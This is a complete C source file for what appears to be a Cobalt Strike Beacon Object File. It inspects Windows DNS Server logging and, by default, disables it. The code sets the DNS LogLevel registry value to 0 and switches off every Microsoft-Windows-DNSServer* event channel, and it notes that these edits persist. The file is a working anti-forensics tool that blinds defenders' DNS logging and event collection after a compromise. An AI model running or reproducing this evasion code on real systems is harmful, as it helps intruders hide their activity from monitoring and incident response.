/*
 * bof-dnsserver-log-disable [disable|status]
 *
 * Inspect or turn off Windows DNS Server diagnostic logging:
 *
 *   HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters
 *       LogLevel     (REG_DWORD, set to 0 to disable debug logging)
 *       LogFilePath  (shown for diagnostics only)
 *       LogFileMaxSize
 *
 *   HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WINEVT\Channels
 *       matching Microsoft-Windows-DNSServer* channel keys -> Enabled=0
 *
 * DNS debug logging is written to a file, while the analytic/operational
 * ETW channels feed event collection.  A DNS Server service restart is
 * normally required for the registry changes to take effect; this BOF does
 * not restart the service automatically.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#define DNS_PARAM_KEY \
    "SYSTEM\\CurrentControlSet\\Services\\DNS\\Parameters"
#define WINEVT_CHANNELS_KEY \
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\WINEVT\\Channels"

static int ci_contains(const char *hay, const char *needle)
{
    int i, j;

    if (!hay || !needle || !needle[0]) return 0;
    for (i = 0; hay[i]; i++) {
        for (j = 0; needle[j]; j++) {
            int a = hay[i + j];
            int b = needle[j];
            if (a >= 'A' && a <= 'Z') a += 'a' - 'A';
            if (b >= 'A' && b <= 'Z') b += 'a' - 'A';
            if (a != b) break;
        }
        if (!needle[j]) return 1;
    }
    return 0;
}

static void query_and_show(HKEY key, const char *name, int show_string)
{
    DWORD type = 0, cb = 0;
    LONG rc;

    rc = ADVAPI32$RegQueryValueExA(key, name, NULL, &type, NULL, &cb);
    if (rc == ERROR_FILE_NOT_FOUND) {
        BeaconPrintf(CALLBACK_OUTPUT, "  %-16s : <not set>\n", name);
        return;
    }
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegQueryValueExA", (DWORD)rc,
                        "cannot read DNS logging value");
        bof_error_context("value", name);
        return;
    }

    if (type == REG_DWORD && cb == 4) {
        DWORD v = 0;
        cb = sizeof(v);
        rc = ADVAPI32$RegQueryValueExA(key, name, NULL, &type,
                                       (LPBYTE)&v, &cb);
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  %-16s : %lu (0x%08lx)%s\n",
                         name, (unsigned long)v, (unsigned long)v,
                         v == 0 ? " [disabled]" : " [enabled]");
        }
    } else if (show_string && (type == REG_SZ || type == REG_EXPAND_SZ)) {
        char buf[512];
        cb = sizeof(buf) - 1;
        bof_memzero(buf, sizeof(buf));
        rc = ADVAPI32$RegQueryValueExA(key, name, NULL, &type,
                                       (LPBYTE)buf, &cb);
        if (rc == ERROR_SUCCESS) {
            buf[sizeof(buf) - 1] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "  %-16s : %s\n", name, buf);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "  %-16s : type=%lu size=%lu\n",
                     name, (unsigned long)type, (unsigned long)cb);
    }
}

static int disable_log_level(HKEY params)
{
    DWORD zero = 0;
    LONG rc = ADVAPI32$RegSetValueExA(params, "LogLevel", 0, REG_DWORD,
                                      (const BYTE *)&zero, sizeof(zero));
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegSetValueExA(LogLevel)", (DWORD)rc,
                        "cannot set DNS debug logging level to 0");
        return 0;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "  [+] LogLevel set to 0 (DNS debug logging disabled)\n");
    return 1;
}

static void handle_channels(int do_disable)
{
    HKEY root = NULL;
    DWORD idx = 0, changed = 0, matched = 0, already = 0;
    LONG rc;
    REGSAM access = KEY_READ | (do_disable ? KEY_SET_VALUE : 0);

    rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, WINEVT_CHANNELS_KEY,
                                0, access, &root);
    if (rc != ERROR_SUCCESS) {
        if (rc == ERROR_FILE_NOT_FOUND)
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] WINEVT Channels key not present\n");
        else
            bof_error_win32("RegOpenKeyExA(Channels)", (DWORD)rc,
                            "cannot open the event channel registry key");
        return;
    }

    for (;;) {
        char name[512];
        DWORD nlen = sizeof(name) - 1;
        HKEY ch = NULL;

        nlen = sizeof(name) - 1;
        rc = ADVAPI32$RegEnumKeyExA(root, idx++, name, &nlen, NULL,
                                    NULL, NULL, NULL);
        if (rc == ERROR_NO_MORE_ITEMS) break;
        if (rc != ERROR_SUCCESS) {
            bof_error_win32("RegEnumKeyExA(Channels)", (DWORD)rc,
                            "channel enumeration stopped early");
            break;
        }
        name[nlen] = 0;
        if (!ci_contains(name, "DNSServer")) continue;
        matched++;

        rc = ADVAPI32$RegOpenKeyExA(root, name, 0, access, &ch);
        if (rc != ERROR_SUCCESS) {
            bof_error_win32("RegOpenKeyExA(channel)", (DWORD)rc,
                            "cannot open DNS Server event channel");
            bof_error_context("channel", name);
            continue;
        }

        {
            DWORD enabled = 0, type = 0, cb = 0;
            int have = 0;
            LONG q = ADVAPI32$RegQueryValueExA(ch, "Enabled", NULL, &type,
                                               NULL, &cb);
            if (q == ERROR_SUCCESS && type == REG_DWORD && cb == 4) {
                cb = sizeof(enabled);
                if (ADVAPI32$RegQueryValueExA(ch, "Enabled", NULL, &type,
                                              (LPBYTE)&enabled, &cb) == ERROR_SUCCESS)
                    have = 1;
            }
            if (have) {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "  channel %-52s Enabled=%lu%s\n",
                             name, (unsigned long)enabled,
                             enabled ? " [enabled]" : " [disabled]");
                if (enabled == 0) already++;
            } else {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "  channel %-52s Enabled=<not set>\n", name);
            }

            if (do_disable) {
                DWORD zero = 0;
                LONG s = ADVAPI32$RegSetValueExA(ch, "Enabled", 0, REG_DWORD,
                                                 (const BYTE *)&zero,
                                                 sizeof(zero));
                if (s == ERROR_SUCCESS) {
                    if (!have || enabled != 0) changed++;
                    BeaconPrintf(CALLBACK_OUTPUT,
                                 "    [+] Enabled set to 0\n");
                } else {
                    bof_error_win32("RegSetValueExA(Enabled)", (DWORD)s,
                                    "cannot disable the DNS Server channel");
                    bof_error_context("channel", name);
                }
            }
        }
        ADVAPI32$RegCloseKey(ch);
    }
    ADVAPI32$RegCloseKey(root);

    if (matched == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] no Microsoft-Windows-DNSServer* channel keys found\n");
    } else if (do_disable) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] DNS channel keys matched: %lu, newly disabled: %lu, "
                     "already disabled: %lu\n",
                     (unsigned long)matched, (unsigned long)changed,
                     (unsigned long)already);
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *action = (char *)"disable";
    int alen2 = 0;
    int do_disable = 1;
    HKEY params = NULL;
    REGSAM access;
    LONG rc;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        action = BeaconDataExtract(&parser, &alen2);
    }
    if (!action || !action[0]) action = (char *)"disable";
    if (bof_stricmp(action, "status") == 0) {
        do_disable = 0;
    } else if (bof_stricmp(action, "disable") != 0) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: dnsserver-log-disable [disable|status]\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ DNS Server logging ================\n");
    access = KEY_READ | (do_disable ? KEY_SET_VALUE : 0);
    rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, DNS_PARAM_KEY, 0,
                                access, &params);
    if (rc != ERROR_SUCCESS) {
        if (rc == ERROR_FILE_NOT_FOUND) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] DNS Server Parameters key not present "
                         "(DNS role not installed?)\n");
        } else {
            bof_error_win32("RegOpenKeyExA(DNS Parameters)", (DWORD)rc,
                            "cannot open DNS Server Parameters (admin required "
                            "to disable)");
            bof_error_context("key", DNS_PARAM_KEY);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] %s\n", DNS_PARAM_KEY);
        query_and_show(params, "LogLevel", 0);
        query_and_show(params, "LogFilePath", 1);
        query_and_show(params, "LogFileMaxSize", 0);
        if (do_disable) disable_log_level(params);
        ADVAPI32$RegCloseKey(params);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] %s\n", WINEVT_CHANNELS_KEY);
    handle_channels(do_disable);

    if (do_disable) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "\n[*] restart the DNS Server service to apply debug and "
                     "channel changes\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] registry edits are persistent; status can be rechecked\n");
    }
}
